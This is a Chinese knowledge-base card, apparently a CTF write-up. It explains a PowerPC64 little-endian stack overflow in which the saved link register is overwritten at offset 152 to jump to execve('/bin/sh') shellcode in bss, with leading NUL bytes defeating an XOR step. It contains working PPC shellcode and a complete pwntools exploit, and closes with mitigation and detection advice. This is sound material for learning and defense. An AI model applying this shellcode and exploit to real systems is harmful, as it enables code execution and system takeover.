---
id: binary-pwn-stack-powerpc64-le-lr-overwrite-bss-shellcode-xor-nul-truncation
title: PowerPC64 栈溢出：memcpy 覆盖保存的 LR（偏移 152 = 0xf0+0x10-0x68）跳 bss 上 execve shellcode，前导 \x00 截断 strlen 绕过 XOR 0xcb
type: scenario
domain: binary
path: binary/pwn/stack
technique: powerpc64-lr-overwrite-bss-shellcode-xor-nul-truncation
tags:
- ppc
- powerpc
- powerpc64
- pwn
- stack-overflow
- ret2shellcode
- lr
- shellcode
- qemu
- pwntools
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: verifier-V1327
  verified_at: '2026-12-16T17:06:45+08:00'
  notes: 已对照原文与2张图核对：img01 EABI 栈帧图（Back Chain Word/LR Save Word/Padding/Parameters/Locals/CR Save/GPR Save/FPR Save，含补字节到8倍数与 Back Chain 指向上一帧栈顶的标注）、img02 pwntools DEBUG 交互（发送 0x8b=139 字节：8 个 00+PPC shellcode+/bin/sh+41 填充+尾地址 48 2b 0d 10 00 00 00 00 即 0x100d2b48；id 回显 uid=1000(kira)）与卡文一致。checksec（powerpc64-64-little/No canary/NX disabled/No PIE 0x10000000/Has RWX）、偏移 0xf0+0x10-0x68=152、buf 0x100D2B40、shellcode 7 指令+内嵌 /bin/sh（0x100D2B48+28=0x100D2B64）、前导 8 字节 NUL 使 strlen=0 跳过 ^0xcb、完整 exp 均核对相符。卡内标题/别名/正文无赛事名（仅图02 用户名 kira）；非 CVE、无受影响版本区间，已 --clear。dedup 仅命中自身，其余 related 非同链；无 sources 字段，domain=binary 与 path 首段一致。未本地复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-powerpc64-le-lr-overwrite-bss-shellcode-xor-nul-truncation/
draft: false
kb_aliases:
- PowerPC 栈溢出
- PPC64 栈溢出
- PPC ret2shellcode
- PowerPC LR 覆盖
- PowerPC shellcode
- lis addi sc execve
- 异或载荷绕过
---

## 一句话结论

PPC64 小端 ELF 程序 `encrypt()` 把全局 `buf` 用 `memcpy(abStack136, buf, 1000)` 拷进 104 字节栈缓冲造成栈溢出，且无 canary、NX 关、无 PIE、bss 全局 `buf`（0x100D2B40）可执行；按 PPC64 栈帧算出保存的 LR（链接寄存器=返回地址）偏移 152（`r31+0xf0+0x10` 与 `r31+0x68` 之差），覆盖 LR 为 bss 中 shellcode 地址；在输入前加 8 字节 `\x00` 让 `strlen` 截断为 0 从而跳过逐字节 `^0xcb` 变换，`sc` 系统调用执行 `execve("/bin/sh",0,0)` getshell。

## 原理

- **PowerPC 寄存器/ABI 要点（原文整理）**：
  - RISC，指令 32 位 4 字节对齐。GPR0-GPR31：r1 栈指针（相当于 esp），r3 第一个参数/返回值，r4-r10 后续参数；LR（链接寄存器）记录子程序返回地址；CTR 计数器，CR 条件寄存器（cr0-cr7 各 4 位），XER 溢出/进位。
  - 调用约定：r0、r3-r12、lr、ctr、xer、fpscr 易失；r1、r14-r31 非易失（须保存／恢复）。
  - 函数序言：`mflr r0; stwu r1,-88(r1); stw r0,+92(r1); stmw r28,+72(r1)`；尾声：`lwz r0,+92(r1); mtlr r0; lmw r28,+72(r1); addi r1,r1,88; blr`——返回地址存在栈上的 LR Save Word，`mtlr` 恢复后 `blr` 返回。
  - EABI 栈帧（图 01）从低地址到高地址：Back Chain Word、LR Save Word（Frame Header）→ Padding（补到 8 字节倍数）→ Function Parameters Area → Local Variables Area → CR Save Word → GPR Save Area → FPR Save Area。
  - 系统调用用 `sc`：r0 为调用号（execve=11），r3/r4/r5 为参数；`bl` 调用子程序，`b` 跳转。
- **漏洞**：`main()` 先 `welcome(); get_input();`（`get_input()` 里 `fgets(buf,1000,stdin)` 读入 bss 全局 `buf`，地址 0x100D2B40），随后 `sVar1 = strlen(buf)` 并按该长度对 buf 逐字节 `buf[i] ^= 0xcb`，再调 `encrypt()`；`encrypt()` 执行 `memcpy(abStack136, buf, 1000)`，而 `abStack136` 只有 104 字节 → 栈溢出。检查：`powerpc64-64-little`、Partial RELRO、No canary、NX disabled、No PIE(0x10000000)、Has RWX segments。
- **LR 覆盖偏移**：汇编 `addi r9, r31, 0x68`（abStack136 在 `r31+0x68`）；尾声 `addi r1, r31, 0xf0; ld r0, sender_lr(r1)`（`sender_lr = 0x10`，保存的 LR 在 `r31+0xf0+0x10`）。偏移 = `0xf0 + 0x10 - 0x68 = 152`，填 152 字节即覆盖 LR。gdb/pwndbg 与程序自带的崩溃信息（NIP/LR）都能验证：输入 152 字节 LR 未变，160 字节时 LR 变成 `aaaa...`。
- **绕过 XOR 0xcb**：输入在 `strlen` 范围上被逐字节异或，两种处理：① 发送前把 payload 先异或一次 0xcb；② 利用 `strlen` 会在 `\x00` 截断——payload 开头放 8 字节 `\x00`，`strlen(buf)=0`，异或循环一次不执行，后面的 shellcode 与地址保持原样（`memcpy` 后续仍按 1000 字节拷）。原文用 ②，故 shellcode 起点为 `buf+8 = 0x100D2B48`，返回地址填 `0x100D2B40+8`。
- **PPC shellcode（execve /bin/sh）**：`xor 3,3,3; lis 3,0x100d; addi 3,3,0x2b64; xor 4,4,4; xor 5,5,5; li 0,11; sc; .long 0x6e69622f; .long 0x68732f`。`lis+addi` 合成 r3=0x100d2b64 指向紧跟 `sc` 的内嵌 `"/bin/sh\0"`（shellcode 起点 0x100D2B48 + 7 条指令 28 字节 = 0x100D2B64），r4=r5=0，r0=11 后 `sc` 触发 execve。

## 触发条件

- PowerPC64 小端目标程序存在栈溢出且无 stack canary；NX disabled 或存在可执行的已知地址内存（此处 bss 全局 buf，无 PIE）；Partial RELRO。
- 输入经过基于 `strlen` 的长度限定变换（此处逐字节 XOR 0xcb）——可用 `\x00` 截断或预先逆变换绕过。
- 能控制溢出数据；有 qemu 模拟环境与 gdb/pwndbg 调试（或用程序崩溃打印的 NIP/LR 自检）。

## 利用步骤

1. `checksec`：Arch `powerpc64-64-little`、No canary、NX disabled、No PIE(0x10000000)、Has RWX segments。
2. Ghidra 反汇编（IDA 7.0 无 PPC 反汇编）：`get_input()` fgets(buf,1000)；main 按 strlen 对 buf 做 `^0xcb`；`encrypt()` 把 buf `memcpy` 1000 字节到 104 字节 abStack136。
3. 定偏移：静态算 `0xf0+0x10-0x68=152`；或 gdb 在 `encrypt+184`（`addi r1,r31,0xf0`）断点看栈上 `0xaaaaaaaa` 与 LR，或输入 152/160 个 'a' 看崩溃输出 LR/NIP 验证。
4. 编写 PPC shellcode：r0=11、r3→"/bin/sh"、r4=r5=0、`sc`；在 `sc` 后内嵌 `"/bin/sh\0"`。
5. 拼 payload：`p64(0) + shellcode`，用 'A' ljust 到 152，再接 `p64(0x100D2B40+8)`（bss 中 shellcode 地址）；`sendlineafter('string\n', rop)`。
6. `blr` 跳到 bss shellcode → `sc` 执行 execve → 交互 shell（图 02：`id` 回显 uid=1000(kira) 等）。

## PoC

```python
from pwn import *
context.log_level = 'DEBUG'
p = process('./ppc')

shellcode = asm("""
xor 3,3,3
lis 3, 0x100d
addi 3, 3, 0x2b64
xor 4,4,4
xor 5,5,5
li 0, 11
sc
.long 0x6e69622f
.long 0x68732f
""")
rop = p64(0) + shellcode          # 前导 8 字节 NUL：strlen=0，跳过 ^0xcb
rop = rop.ljust(152, 'A')         # 填充到 saved LR
rop += p64(0x100D2B40 + 8)        # LR -> bss buf+8 的 shellcode

p.sendlineafter('string\n', rop)
p.interactive()
```

## 变体与关联

- 同架构无关的 ret2shellcode / bss shellcode 思路：[[binary-pwn-stack-mips-stack-leak-length-tamper-ret2shellcode]]、[[binary-pwn-stack-mips-srop-sigreturn-bss-execve]]、[[binary-pwn-stack-ipfind-dcs960l-fivi-base64-mipseb-ret2shellcode]]、[[binary-pwn-stack-arm32-r11-read-bss-pivot-shellcode]]、[[binary-pwn-stack-ret2shellcode-mprotect-bss-rwx-page]]。
- 变体：XOR 变换可用「发送前预先异或」替代 `\x00` 截断；若 NX 开启则需改走 ROP/SROP/·mprotect 等（本文未涉及）。
- 要点：PPC 返回地址在栈上通过 LR Save Word + `mtlr`/`blr` 恢复，覆盖 LR 即等效 x86 覆盖返回地址；syscall 号与参数寄存器（r0=11、r3-r5）与 x86 不同需按架构重写 shellcode。

## 检测与防御

- 编译缓解：开启 stack canary（-fstack-protector）、NX（bss 不可执行）、PIE/ASLR；不要编译出固定地址的 RWX 段。
- 代码：栈拷贝用 `sizeof(dst)` 或已校验的长度（strlen 结果/上限），不要 `memcpy(dst, src, 1000)` 到小缓冲；输入变换不要用会被 `\x00` 截断的 `strlen` 计算长度。
- 检测：架构相关栈溢出（LR 被覆盖）会导致进程崩溃在不可执行/非法地址（NIP/LR 被填充值覆盖，可作崩溃特征）；对 PPC 设备固件/程序做级联审计时重点检查固定地址可执行 bss 与字符串变换逻辑。
